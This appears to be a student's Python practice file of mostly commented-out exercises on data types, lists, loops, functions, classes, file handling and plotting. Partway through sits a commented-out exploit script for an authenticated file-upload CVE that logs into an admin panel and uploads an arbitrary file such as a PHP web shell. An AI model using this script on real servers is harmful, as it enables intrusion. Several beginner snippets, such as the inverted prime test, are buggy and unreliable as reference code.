# # #subtraction
# # a=9
# # b=4
# # print(a-b)
# # #division
# # a=7
# # b=3
# # print(a%b)
# # #addition
# # l=1
# # x=5
# # print(l+x)


# # comparison
# # a=19
# # print(a>13)
# # a=15
# # print(a<12)


# # a=12
# # b=15
# # print(a==b)

# # a=7
# # b=9
# # print
# # (a>=b)

# # c = 45
# # d = 655
# # print(c!=d)


# #subtraction 
# # a=5
# # b=56
# # print(a-b)


# # a=7
# # b=9
# # print(a>b)

# # a=5
# # b=4
# # print(a>b)

# # a=8
# # b=24
# # print(a>b)


# # a=12
# # b=24
# # print(a==b)

# # a=24
# # b=12
# # print(a==b)


# # a=16
# # print(a>17)

# # a=18
# # print(a>15)

# # c=80
# # d=333
# # print(c!=d)

# # c=444
# # d=56
# # print(c!=d)

# # c=44
# # d=44
# # print(c!=d)


# # if age 18

# # a=18
# # print(a>17)


# # age =19

# # if age>18:

# #     print("if you are eligible")

# # else:
    
# #     print("if you are not eligible")

# # age =17

# # if age>18:

# #     print("if you are eligible")

# # else:

# #     print("if you are not eligible")

    
# #     a=27

# #     print(type(a))

# #     b="13"

# #     print(type(b))

# #     c=10.88

# #     print(type(c))

# #     x=16
# #     y=12
# #     print(x==y)

# #     z=True

# #     print(type(z))

# #     cd="25"

# #     print(type(cd))


# # data type tells us which type of data a variable holds or we can say store 

# # int-- int holds numerical values 

# # string--string holds textual dataand everthing that is between inside the quotes or treatedas string 

# # float--float holds decimal value 

# # bool--bool holds true or false value


# # a=34
# # print(type(a))


# # b="54"

# # print(type(b))



# # list a data structure that stores multiple items or values into a single variable ,
# # its odered ,it's indexed

# # index is a numerical location of an item/value presented in a particular variable 

# # it=["arfat,'murtaza",12,67,56,90,true]



# # pt=['wasiq',12,90,'arfat','wareed',10.89,True]
# # pt[3]= 'zeeshan'  #here we update the list
# # pt.append('taha') #here we simply add
# # pt.insert(3,'zamin')#here we add value by index 
# # print(pt)


# # lt=['arfat','wasiq',17,75,46.90,True]
# # lt[1]='rasiq'        #here we update existing value
# # lt.append('mariya')  #here we append means when we didnt add by index
# # lt.insert(1,'umer')  #here we add a value with the help of index
# # print(lt)-


# #list stores multiple items in a single variable,it's ordered,its indexed,its mutable(changeble)
# # #index is a numerical location of item presented in a particular variable
# # pt=[13,'arfat',23.94,'danish','malik']
# # pt[1]='murtaza'#here we update the existing value
# # pt.append('rahul')#here we add with value
# # pt.insert(3,'amit')#here we add the index
# # pt.remove('malik')#here we remove by value
# # pt.pop(3)#here we remove index
# # print(len(pt))
# # print(pt)

# # #tuple stores multiple item into single variable,its ordered,its indexed,its immutable
# ak=(23,'arfat','aniyat',20,25)
# print(type(ak))


# from ok import ak
# print(ak)



# #set stores multiple item into single variable,its unordered,its un indexed,it's sometimes immutable and mutable 
# # rt={'arfat',24,67,'khan','umair'}
# # rt.add("aniqa")
# # rt.remove('arfat')
# # print(rt)

# # dictionary stores mutiple items into a single variable through the process of key-value pairs,it's odered,its un indexed

# dt={
#     "name":"arfat",
#     "roll-no":25,
#     "id":25,
#     "class":"7th"
# }
# print(dt)

#nested list 

# # pt=[['Arfat','Umer',13,54,70],  ['Bhat','Sahil',True,92],  ['Uzair','Umi',45,True]]

# # print=(pt[1][1])
# # print=(pt[2][1])
# # print=(pt[0][1])
# # print=(pt[1][2])
# # print=(pt[2][0])
# # pt=[2][4]= ('true')
# # pt.append('arfat')


# # pt[1].insert(1,'Aniyat')
# # del pt [0][1]
# # print(len(pt))
# # print(pt)

# # # nested list
# # lt=[['Amir','Abdul',12,54,78],  ['Khan','Amina',True,78],  ['ubi','kumi',54,76,True]]
# # print(lt[1][1])
# # print(lt[0][2])
# # print(lt[2][4])
# # print(lt[1][2])
# # print(lt[2][0])

# # lt[2][2]='aniqa'  #here we update
# # lt.append('wasiq')
# # lt[1].insert(1,'taha')  #here we add by index
# # del lt [0][1]           #here we delete
# # print(len(lt))
# # print(lt)



# # pt=[ [['araft','khan',14,63.87] ,['umair','rahul',7,True]],  [['false',70.87],  ['aalim','maryam','saalim']]  ]


# # pt[0][1][0]='umar'
# # pt[1][0].insert(0,'aniyat')
# # pt[0].append('wasim')
# # print(pt)

# # print(pt[0][1][0])
# # print(pt[1][1][0])
# # print(pt[0][1][1])
# # print(pt[0][0][1])
# # print(pt[0][0][3])
# # print(pt[1][1][2])
# # print(pt[1][0][0])



# # print(pt[1][0][1])
# # print(pt[0][0][0])
# # print(pt[1][1][0])
# # print(pt[0][1][2])


# # dt={
# #     1:{"name":{'fname':"arfat",'lname':"bhat"},'adress':{"pin-code":192304,'ladress':"pulwama"}},
# #     2:{"name":{"fname":"aniyat","lname":"khan"},'adress':{"pin-code":192302,'ladress':"shopian"}}

# # }
# # print(len(dt[1]['name']['fname']))
# # dt[2]['name']={'fname':"aayan",'lname':"shabir"}
# # dt[1]['name']['fname']='aniqa'
# # dt[3]={"name":{"fname":"ateeb","lname":"dar"},"adress":{"pin-code":192302,'ladress':"pampore"}}#here we add 3rd key


# # print(dt[1]['name']['fname'])
# # print(dt[2])
# # print(dt[3])


# # ad=False
# # print(type(ad))


# # lt={

#      1:{"name":{'product':'tshirt','serial':4},'adress':{'local adress':'pulwama','category':44}},
#      2:{"name":{'product':'pant','serial':5},'adress':{'local adress':'shopian','category':64}},


#    }
# # lt[2]['serial']=7
# # print(lt)


# # password=input("enter password")

# # if password=="python296":
# #  print("access granted")
# # else:
# #  print("access not granted")     


    

# num =10
# if num > 0:
#     print("psitive")
# else:
#     print("negative")


# def greet (user):
#     return f"welcome, {user}!"

# print(greet("alice"))
# child1 = {
#   "name" : "Emil",
#   "year" : 2004
# }
# child2 = {
#   "name" : "Tobias",
#   "year" : 2007
# }
# child3 = {
#   "name" : "Linus",
#   "year" : 2011
# }

# myfamily = {
#   "child1" : child1,
#   "child2" : child2,
#   "child3" : child3
# }
# Equals: a == b
# Not Equals: a != b
# Less than: a < b
# Less than or equal to: a <= b
# Greater than: a > b
# Greater than or equal to: a >= b



# a=5
# b=3
# print(a+b)


# dt={
    
#     1:{"name":{"fname":"arfat","mname":"riyaz","lname":"bhat"}},
#     2:{"adress":{"pin-code":192305,"lname":"pulwama"}},
#     3:{"class":{"section":'A',"Roll-no":28}}
# }
# dt[1]['name']["first"]='hazik'
# dt[3]['name']='aniqa'
# print(dt)


# pt={

#     1:{"name":{"fname":"anayat","mname":"riyaz","lname":"bhat"}},
#     2:{"name":{"fname":"arfat","mname":"farooq","lname":"khan"}}
    
# }
# pt[1]['name']["first"]="ateeb"
# pirnt(pt[2]['class']['section'])
# print(pt)


# grade=input('enter your grade')

# if grade=="A":
#     print("topper")

# else:
    
#     print=("fail")



# grade=input('enter your year')
# if grade==("september"):
#     print('petrol, rupees: 100')
# elif grade==('october'):
#     print('petrol,rupees:110')
# elif grade==('december'):
#     print('petrol,rupees:120')

# else:
#     print('august,petrol:90')


# grade=input('enter your age')
# if grade==("2010"):
#     print('age=19')
# elif grade==('2015'):
#     print('age=23')
# elif grade==('2024'):
#     print('age=27')
# else:
    # print('age=17')

#type casting means when we convert one data type into another

# age=int(input('enter your age'))
# if age>21:
#     print('you can go america')
# else:
#     print('you can not go america')
# and operator simply means both the condition should be true
# sage=int(input('enter an age:-'))
# bage=int(input('enter an age:-'))
# # if sage >22 and bage >32:
# #     print ('you can go')
# # else:
# #     print('you cannot go')
#or operator means one of the conditions should be true

# if sage>23 or bage>14:
#     print('you can go')
# else:
#     print('you cannot go')
#positive ,negative and zero number
# num=int(input('enter an number'))
# if num>0:
#     print('positive')
# elif num==0:
#   #  print('you enter zero')
# else:
#     print('negative')
#odd and even number

# f3=int(input('enter an number:-'))

# if f3% 2==0:
#     print('even number')
# else:
#     print('odd number')




# student information
# name=input("enter students name")
# #marks (float)
# english=float(input("english:"))
# math=float(input("math:"))
# science=float(input("science:"))
# computer=float(input("computer:"))
# urdu=float(input("urdu:"))

# #calculate total and percentage
# total=english+math+science+computer+urdu
# percentage=total/5
# #performance category
# if percentage>=90:
#     print("topper")

# elif percentage>=75:
#     print("good")

# elif percentage>=50:
#     print("average")

# elif percentage>=33:
#     print("below average")

# else:
#     print("fail")



# marks=float(input("enter your marks"))

# if marks>=90:
#     print("topper")

# elif marks>=80:
#     print("good")

# elif marks>=70:
#     print("average")

# elif marks>=60:
#     print("below average")

# else:
#     print("fail")



# calculator.
# u1=float(input('enter your first number:-'))
# num=input('enter an operator +,-,*,/,%')
# u2=float(input('enter an second number:-'))

# if num =='+':
#     print(u1+u2)

# elif num=='-':
#     print(u1-u2)

# elif num=='*':
#     print(u1*u2)

# elif num=='/':
#     print(u1/u2)

# elif num=='%':
#     print(u1%u2)

# else:
#     print('invalid operator')


# b1=float(input('enter your first number:-'))
# to=input('enter an operator *,/,+,')
# b2=float(input('enter your second number:-'))


# if to =='*':
#     print(b1*b2)

# elif to=='/':
#     print(b1/b2)

# elif to=='+':
#     print(b1+b2)

# else:
#     print('invalid operator')





    # try-except is a method to handle an error gracefully


# login form
# username=input('enter your name:-')
# password=input('enter your password:-')

# if password=='121212':
#     if username=='arfat':
#         print('login successfull')

#     else: 
#         print('invalid username')
    

# else:
#     print('invalid password')


# username=input('enter your name')
# password=input('enter your password')
# if username=='arfat':
#         if password=='54321':
#             print('login successfull')
#         else:
#             print('invalid password')

# else:
#         print('invalid username')



# username=input('enter your username')
# password=input('enter your password')

# if username=='arfat':
#       if password=='788958':
#             print('login successfull')

#       else:
#             print('invalid password')

# else:
#       print('invalid username')


#0+1=1+1=2
# i=10
#loop:- is a method that runs multiple times untill it met a specific condition or we can say the condition should be true 
#i:-is a temporary variable and its starts by default from 0
#range:-tell us from where we have to start and to end and its also how many steps we skip

# for i in range(1):
#     print (' my name is arfat ils student')
    



# tab=5
# for i in range(1,21):
#     res=tab *i
#     print(res)

# tab=int(input('enter your number:-'))
# for i in range(1,11):
#     res=tab*i
#     print(tab,'x',i,'=',res)



# for i in range(13):
#     print('bhat arfat')
# tab=5
# for i in range (1,11):
#     res=tab*i
# print(res)

# bad=int(input('enter your number:-'))
# for i in range(1,11):
#     res=bad*i
#     print(bad,'x',i,'=',res)



# name="bhat arfat"
# age=17
# # price=30.99
# print('my name is:-',name)
# print('my age is:-',age)


# pt=['arfat','bhat','hello',13,43,97,True]
# for lt in pt:
#     print(lt)



# dt={
#     "name":"arfat",
#     "Roll":'12',
#     "address":"pulwama",
# }
# for z,a in dt.items():
#     print(z,a)


# num=[23,65,98,101,29,51,101]
# flag=0
# x=int(input('enter an number:-'))

# for numsss in num:
#     if x==numsss:
#         flag=1

# if flag==1:
#     print('it is in the list')
# else:
#        print('it is not in the list')

# num=[44,88,101,54,787,]
# flag=0
# x =int(input('enter an number'))
# for numsss in num:
#     if x==numsss:
#         flag=1
# if flag==1:
#     print('it is in the list')

# else:
#     print('it is not in the list')

# num=[55,78,88,67,56,43,90,]
# flag=0
# x=int(input('enter an number'))
# for numsss in num:
#     if x==numsss:
#         flag=1
# if flag==1:
#     print('it is in the list')
# else:
#        print('it is not in the list')



# op=[88,67,54,76,98,70,34,32,0]
# flag=0
# x=int(input('enter an number'))
# for numsss in op:
#      if x==numsss:
#           flag=1
# if flag==1:
#      print('it is in the list')

# else:
#      print('it is not in the list')



# num=[65,78,646,]
# flag=0
# x=int(input('enter an number'))
# for numsss in num:
#      if x==numsss:
#           flag=1
# if flag==1:
#      print('it is in the list')
# else:
#      print('it is not in the  list')



# n=int(input('enter your number:-'))

# if n<=1:
#     print('not prime')
# else:
#     for i in range(2,n):
#         if n%i==0:
#             print(n,'prime number')
#             break
#         else:
#              print(n,'not prime number')



# n=int(input('enter your number'))
# if n<=1:
#     print('not prime')
# else:
#     for i in range(2,n):
#         if n%i==0:
#             print(n,'prime number')
#             break
#         else:
#             print(n,'not prime number')



# palindrome 

# word= input('enter an word')
# rev=""
# for ch in word:
#     rev=ch+rev

# if rev== word:
#     print('palindrome')

# else:
#     print('not palindrome')

    
# pt=['arfat','eshaan','wasiq',136,89]
# print(pt[1:3])
# print(pt[0:1])
# print(pt[-2])
# print(pt[-3])
# print(pt[3])
# print(pt[2])

# word=input('enter an word')
# rev=""
# for lh in word:
#     rev=lh+rev
# if rev==word:
#     print('palindrome')

# else:
#     print('not palindrome')

# sub=input('enter an word')
# rev=""
# for kl in sub:
#     rev=kl+rev
# if rev==sub:
#     print('palindrome')
# else:
#     print('not palindrome')

#try-except is a method to handle error gracefully
#while loop

# while True:
        
#         b1=float(input('enter your first number:-'))
#         to=input('enter an operator *,/,+,')
#         b2=float(input('enter your second number:-'))


#         if to =='*':
#             print(b1*b2)

#         elif to=='/':
#             print(b1/b2)

#         elif to=='+':
#             print(b1+b2)

#         else:
#             print('invalid operator')

#         to=input('enter z to repeat')
#         if to!='z':
#             break
    


# while True:
#     f3=int(input('enter an number:-'))

#     if f3% 2==0:
#         print('even number')
#     else:
#         print('odd number')

#     fr=input('enter u to repeat')
#     if fr!='u':
#         break


# # palindrome
# while True:
#     word= input('enter an word')
#     rev=""
#     for ch in word:
#         rev=ch+rev

#     if rev== word:
#         print('palindrome')

#     else:
#         print('not palindrome')
#     tt=input('enter y to repeat')
#     if tt!='y':
#         break


# a=50
# b=90
# sum=a-b
# print(sum)


#functions is a block of code(indentation),its reusable, it keeps our code in organised way, it only run when get called
#arguement passes is a method when we pass a value from function where its called to it real function

# def add(x,y):
#      return x+y

# def add():
#     a=14
#     b=67
#     print(a+b)
# add()


# def primenumber(x):
    

#     if x<=1:
#         print('not prime')
#     else:
#         for i in range(2,x):
#          if x%i==0:
#             print(x,'prime number')
#             break
#         else:
#                 print(x,'not prime number')

# x=int(input('enter an number'))
# primenumber(x)


# def palindrome(word):
    
#     rev=""
#     for u in word:
#             rev=u+rev

#     if rev== word:
#         print('palindrome')

#     else:
#         print('not palindrome')

# word=input('enter an number')
# palindrome(word)




# def calculator(b1):
    

#     if to =='*':
#         print(b1*b2)

#     elif to=='/':
#         print(b1/b2)

#     elif to=='+':
#             print(b1+b2)

#     else:
#         print('invalid operator')

# b1=float(input('enter your first number:-'))
# to=input('enter an operator *,/,+,')
# b2=float(input('enter your second number:-'))
# calculator(b1)


# def evenodd(u):

#     if u% 2==0:
#             print('even number')
#     else:
#         print('odd number')

# u=int(input('enter an number'))
# evenodd(u)
        

# from ok import evenodd
# n = int(input("Enter a number"))
# evenodd(12)



# from ok import palindrome
# word=input('enter an word')
# palindrome('eye')


# from ok import calculator
# b1=float(input('enter your number'))
# calculator(b1)


# a=int('25')
# b=float('45.4')

# sum=a+b
# print(type(a+b))

# a=3.14
# a=str(a)
# print(type(a))

# lambda function is a small anonymous function which is used to small tasks

# add = lambda x,y: x+y

# num=['14','53','64','66','78']
# sq=list(map(lambda x:int(x),num))
# print(sq)


# evenodd=lambda x:'even number'if x%2==0 else 'odd number'
# n1=int(input('enter an number'))

# print(evenodd(n1))


# lt=[34,54,65,67,78,89]
# sq=list(map(lambda x:x*2,lt))
# print(sq)

# num=['23','45','67','60','78']
# lt=list(map(lambda x:int(x),num))
# print(lt)

# evenodd=lambda x:'even number' if x%3==0 else 'odd number' 
# n1=int(input('enter an number'))
# print(evenodd(n1))


# students=[

#     {'name':'arfat','marks':45},
#     {'name':'zeeshan','marks':32},
#     {'name':'wareed','marks':67},
#     {'name':'zamin','marks':23},
#     {'name':'aniyat','marks':90}
# ]
# sq=list(filter(lambda x:x['marks']>=33,students))
# print(sq)


# num=['ARFAT,','ZEESHAN','WAREED','ZAMIN']
# sq=list(map(str.lower,num))
# print(sq)

# num=['arfat','zeeshan','wareed','zamin']
# sq=list(map(str.upper,num))
# print(sq)


# num=[20,15,76,90,45,32]
# sq=list(filter(lambda x:x%2==0,num))
# print(sq)


# num=[25,76,-71,90,-45,32]
# sq=list(filter(lambda x:x>0,num))
# print(sq)


# students =[
#     {'name':'arfat','marks':90},
#     {'name':'wareed','marks':80},
#     {'name':'khan','marks':76},
#     {'name':'bhat','marks':23},
#     {'name':'zeeshan','marks':12},
#     {'name':'mohsin','marks':33},

# ]

# sq=list(filter(lambda x:x['marks']>=33,students))
# print(sq)


# name=['ARFAT','BHAT','KHAN','WAREED','ZEESHAN']
# sq=list(map(str.lower,name))
# print(sq)

# name=['arfat','baht','umair','khan','shayees']
# sq=list(map(str.upper,name))
# print(sq)

# num=[23,78,-89,90,-76,-65,-54,777]
# sq=list(filter(lambda x:x>0,num))
# print(sq)


# num=[67,65,90,87,10001,564,54,60]
# sq=list(filter(lambda x:x%2==0,num))
# print(sq)




# nested loop:-when we have loop inside a loop
# for i in range(5):
#     for j in range(3):
#           print(j)


# sen=input('enter an sentences:-')
# word=sen.split('remove(word)')
# print(word)

# num=[20,30,90,65,65,32]
# sq=list(set(num))
# print(sq)

# for i  in range (3):

#     for j in range (3):
#      print('hello world')


# num=[45,67,89,156,43,121]
# num.sort(reverse=True)
# print(num[+2])


#oops :-object oriented programming language (oops) is way of writing your code in more organized and archetecture way.

#class:- is a blueprint what is used to create real thing or we can say an object.

#object:-is a real thing that has created from class.

#oops have four principle.
#encapsulation.
#polymorphism.
#inheritance.
#abstraction.


# class ok:
#     def greeting(self):
#         print('hello world')

#     def goodbye(self):
#         print(self)
# print('good by will meet you')

# lp=ok()#object get created fro class.
# lp.goodbye()

# class calculator:
#     def math(self):
                

#         b1=float(input('enter your first number:-'))
#         to=input('enter an operator *,/,+,')
#         b2=float(input('enter your second number:-'))


#         if to =='*':
#                 print(b1*b2)

#         elif to=='/':
#                 print(b1/b2)

#         elif to=='+':
#                 print(b1+b2)
#         else:
#                 print('invalid operator')
# cal=calculator()
# cal.math()




# class palindrome
#     def check_word(self):
#      word= input('enter an word:')
#     rev=""
#     for char in word:
#         rev=char+rev

#     if rev==char:
#         print('palindrome')

#     else:
#         print('not palindrome')

# pal=palindrome()
# pal.word()


# class palindrome:
#     def check_word(self):
#         word=input('enter a word:')
#         rev=""
#         for char in word:
#             rev=char+rev
#         if rev== word:
#             print('palindrome')
#         else:
#             print('not palindrome')

# pal=palindrome()
# pal.check_word()
    
    

# class marks:
#     def check_word(self):

#         marks=float(input("enter your marks"))

#         if marks>=90:
#             print("topper")

#         elif marks>=80:
#             print("good")

#         elif marks>=70:
#             print("average")

#         elif marks>=60:
#             print("below average")

#         else:
#             print("fail")


# mar=marks()
# mar.check_word()




# class loop:
#      def check_loop(self):
        

#         op=[88,67,54,76,98,70,34,32,0]
#         flag=0
#         x=int(input('enter an number'))
#         for numsss in op:
#             if x==numsss:
#                 flag=1
#         if flag==1:
#             print('it is in the list')

#         else:
#             print('it is not in the list')

# lo=loop()
# lo.check_loop()



# class num:
#     def check_num(self):
#         num=['ARFAT,','ZEESHAN','WAREED','ZAMIN']
#         sq=list(map(str.lower,num))
#         print(sq)
# uo=num()
# uo.check_num()



#encapsulation means bundling of data.
#abstraction means hiding the complexity of your task.

# class project:
#     def hello(self):
#         print('hello sir')

#     def bye (self):
#         print('will you see soon')

#     def wait (self):
#         print('wait in ils')

# pro=project()
# pro.hello()
# pro.bye()
# pro.wait()

# print()



#polymorphism mean same function different behaviour.

# class dog:
#     def speak(self):
#         print("bow bow")

# class cat:
#     def speak(self):
#         print("meow meow")

# d=dog()
# c=cat()
# d.speak()
# c.speak()

#inheritance:we can inherit properties from parent calss to child class

# class Animal:
#     def speak(self):
#         print("Animal speaks")

#     def walking(self):
#         print("Animal walks very fast")

# class dog(Animal):
#     def bark(self):
#         print("dog barks")

# d=dog()
# d.bark()
# d.speak()
# d.walking()

# from ok import Animal
# print()


# constructor is a method that run automatically when a object of a class is created.

# class Ils:
#     def __init__(self):
#         print("hello this is arfat from ils")
#         self.student()

#     def student(self):
#         print("arfat")
#         print("zamin")
#         print("wareed")
#         print("zeeshan")
#         print("anayat")

#     def bye(self):
#         print("bye guys")

# ils=Ils()






# from ok import Ils
# print()




# class calculator:
#     def __init__ (self):

                

#         b1=float(input('enter your first number:-'))
#         to=input('enter an operator *,/,+,')
#         b2=float(input('enter your second number:-'))
#         if to =='*':
#                 print(b1*b2)

#         elif to=='/':
#                 print(b1/b2)

#         elif to=='+':
#                 print(b1+b2)

#         else:
#                 print('invalid operator')

# cal=calculator()


# from ok import cal
# print()


# class calculator:
#     def __init__(self):
#         print("welcome to arfat made by calculator")

    

#     def addition(self,a,b):
#         print(a+b)

#     def subtraction(self,a,b):
#         print(a-b)

#     def multiplication(self,a,b):
#         print(a*b)

#     def division(self,a,b):
#         print(a/b)

# cal=calculator()



# from ok import evenodd
# print(evenodd)


#file handling:-file handling is the process of reading and writing data to a file. in python, there are two types of files text files and binary files.text files are human-readable files that contain plain text,while binary files contain data in a format that is not human-readable.



# file=open("arfat.txt",'w')
# file.write("i am from ils")
# file.close()


# file=open('arfat.txt','r')
# l=file.read()
# print(l)


# file=open("arfat.txt",'a')
# file.write("i am from pulwama")
# file.close()


# file=open(r"C:\Users\HP\OneDrive\Desktop\arfat.txt",'r')
# d=file.read()
# print(d)


# file=open(r"C:\Users\HP\OneDrive\Desktop\arfat.txt",'r')
# l=file.read()
# print(l)





# with open("arfat.txt",'r') as f:
#     d=f.read()
#     print(d)


# with open ("arfat.txt",'a') as f:
#     f.write("  and i live in pulwama")


# with open(r"C:\Users\HP\OneDrive\desktop\ils.txt",'w')as f:
#     f.write("hi i am from ils\n")
#     f.write("hi i am from pulwama")



# import turtle

# screen=turtle.Screen()
# screen.title("my first turtle program")
# screen.bgcolor("black")

# sat =turtle.Turtle()
# sat.speed(5)
# sat.color("red")
# sat.pensize(5)

# sat.penup()
# sat.goto(-30, -20)
# sat.pendown()

# for _ in range(4):
#     sat.forward(100)
#     sat.left(90)

# sat.penup()
# sat.goto(50, 50)
# sat.pendown()

# for _ in range(3):
#     sat.forward(100)
#     sat.left(120)
#     sat.forward(100)
#     sat.left(120)

# sat.penup()
# sat.goto(-100, 100)
# sat.pendown()

# for _ in range(3):
#     sat.forward(100)
#     sat.left(120)
#     sat.forward(100)
#     sat.left(120)

# sat.penup()
# sat.goto(-150, -150)
# sat.pendown()
# sat.goto(-150, 150)


# sat.penup()
# sat.goto(150, -150)
# sat.pendown()
# sat.left(90)
# sat.forward(300)
# sat.circle(50)

# turtle.done()

# import asyncio
# import httpx
# from urllib.parse import * 
# import argparse
# from bs4 import BeautifulSoup
# import json


# async def main(url, user, password, file):
#     async with httpx.AsyncClient(verify=False) as client:
#         url_login = urljoin(url, "/admin/login")
#         upload_url = urljoin(url, "/admin/tinymce/upload")
#         get_tokens = await client.get(url=url_login)
#         soup = BeautifulSoup(get_tokens.text, 'html.parser')
#         _token = soup.find('input').get('value')

#         login_data = {
#             "_token": _token,
#             "email": user,
#             "password": password
#         }

#         login_r = await client.post(url=url_login, data=login_data)
#         xsrf_token = login_r.cookies.get("XSRF-TOKEN")
#         headers = {
#             "X-XSRF-TOKEN": unquote(xsrf_token)
#         }

#         with open(file, 'rb') as o_file:
#             r = await client.post(url=upload_url, files={"file": (o_file.name, o_file, "image/jpeg")}, headers=headers)
#             if r.status_code == 200:
#                 exploit_url = r.json().get('location')
#                 print(f'[+] File uploaded successfully.\nPath to file: {exploit_url}')
#             else:
#                 print('[-] File not uploaded.')
# parser = argparse.ArgumentParser(description="Exploit for CVE-2026-38526, authenticated file upload.")

# parser.add_argument('-t', '--target', required=True, help="Target url. E.g. http://127.0.0.1")
# parser.add_argument('-u', '--user', required=True, help="Email.")
# parser.add_argument('-p', '--password', required=True, help="Password.")
# parser.add_argument('-f', '--file', required=True, help="File to upload (/home/user/shell.php).")

# args = parser.parse_args()

# if __name__ == 'hafsaaaaaa.02':
#     asyncio.run(main(args.target, args.user, args.password, args.file))


# import numpy as np
# import matplotlib.pyplot as plt

# t=np.linspace(0, 2*np.pi, 1000)
# r=1 + 0.5 * np.sin(5 * t)
# x=r * np.sin(t)
# y=r * np.cos(t)

# plt.figure(figsize=(6, 6))
# plt.plot(x, y, color='purple')
# plt.fill(x, y, color='purple',alpha=0.6)
# plt.axis('equal')
# plt.title('Unique symmetric Flower')
# plt.show()


# import turtle
# import math 

# t= turtle.Turtle()
# t.speed(100000)
# turtle.bgcolor("black")
# t.color("purple")
# t.penup()
# t.goto(0,0)
# t.pendown()

# for i in range(8000):
#     t.forward(100)
#     t.right(600)
#     t.forward(100)
#     t.left(45)
#     t.forward(100)
#     t.right(405)
#     t.forward(100)
#     t.left(45)
#     t.right(2)

# turtle.done()




# import random
# number_to_guess=random.randint(1,1000000)
# attempts=12
# print('i have chosen a number between 1 and 100.try to to guess it!')

# while True:
#     guess=int(input('enter your guess:'))
#     attempts += 1
#     if guess < number_to_guess:
#         print('the number is higher,try again!')
#     elif guess > number_to_guess:
#         print('the number is lower,try again!')

#     else:
#         print(f'Exactly! you got it in {attempts} attempts.')

#         break
    



# from http.server import SimpleHTTPRequestHandler, HTTPServer

# class MyHandler(SimpleHTTPRequestHandler):
#     def do_GET(self):
#         if self.path == '/':
#             self.send_response(200)
#             self.send_header('Content-type', 'text/html')
#             self.end_headers()
#             self.wfile.write(b'<html><body><h1>Hello, World!</h1><p>This is a simple website served by Python.</p></body></html>')
#         else:
#             super().do_GET()

# server_address = ('', 8000)  # खाली सर्वर ऐड्रेस, और 8000 पोर्ट इस्तेमाल करेंगे
# httpd = HTTPServer(server_address, MyHandler)
# print("सर्वर चालू है, http://localhost:8000 पर जाओ")
# httpd.serve_forever()




# from flask import Flask, request, render_template

# app = Flask (_name_)

# @app.route('/')
# def index():
#     return render_template('index.html')

# @app.route('/submit', methods=['POST'])
# def submit():
#     name = request.form['name']
#     return f'<h1>नमस्ते, {name}!</h1>'

# if _name_ == '_main_':
#     app.run(debug=True)



# from turtle import *
# from colorsys import *
# setpos(0,80)
# speed(0)
# bgcolor('black')
# pensize(2)
# h=0.71
# for i in range(150):
#     c=hsv_to_rgb(h,1,1)
#     color(c)
#     h+=0.004
#     circle(140 -1,90)
#     lt(90)
#     lt(20)
#     circle(140 -1,90)
#     lt(18)
# hideturtle()


import matplotlib.pyplot as plt
from mpl_toolkits.mplot3d import Axes3D

fig=plt.figure()
ax=fig.add_subplot(111,projection='3d')

ax.scatter([1,2,3,4,5],[5,6,7,8,9],[9,10,11,12,13],c='r',marker='o')
ax.scatter([14,15,16,17,18],[18,19,20,21,22],[22,23,24,25,26],c='b',marker='^')
ax.set_xlabel('X Label')
ax.set_ylabel('Y Label')
ax.set_zlabel('Z Label')
plt.legend(['Group 1','Group 2'])
plt.xticks(rotation=25)
plt.yticks(rotation=90)
plt.grid()
plt.tight_layout()
plt.subplots_adjust(left=0.1, right=0.9, top=0.9, bottom=0.1)
plt.xlim(0, 20)
plt.ylim(0, 30)
plt.color_sequences = ['#FF5733', '#33FF57', '#3357FF', '#F333FF', '#33FFF5']
plt.title('3D Scatter Plot')
plt.savefig('3d_scatter_plot.png', dpi=300, bbox_inches='tight')
plt.savefig('3d_scatter_plot.pdf', dpi=300, bbox_inches='tight')
plt.magnification = 1.5
plt.show()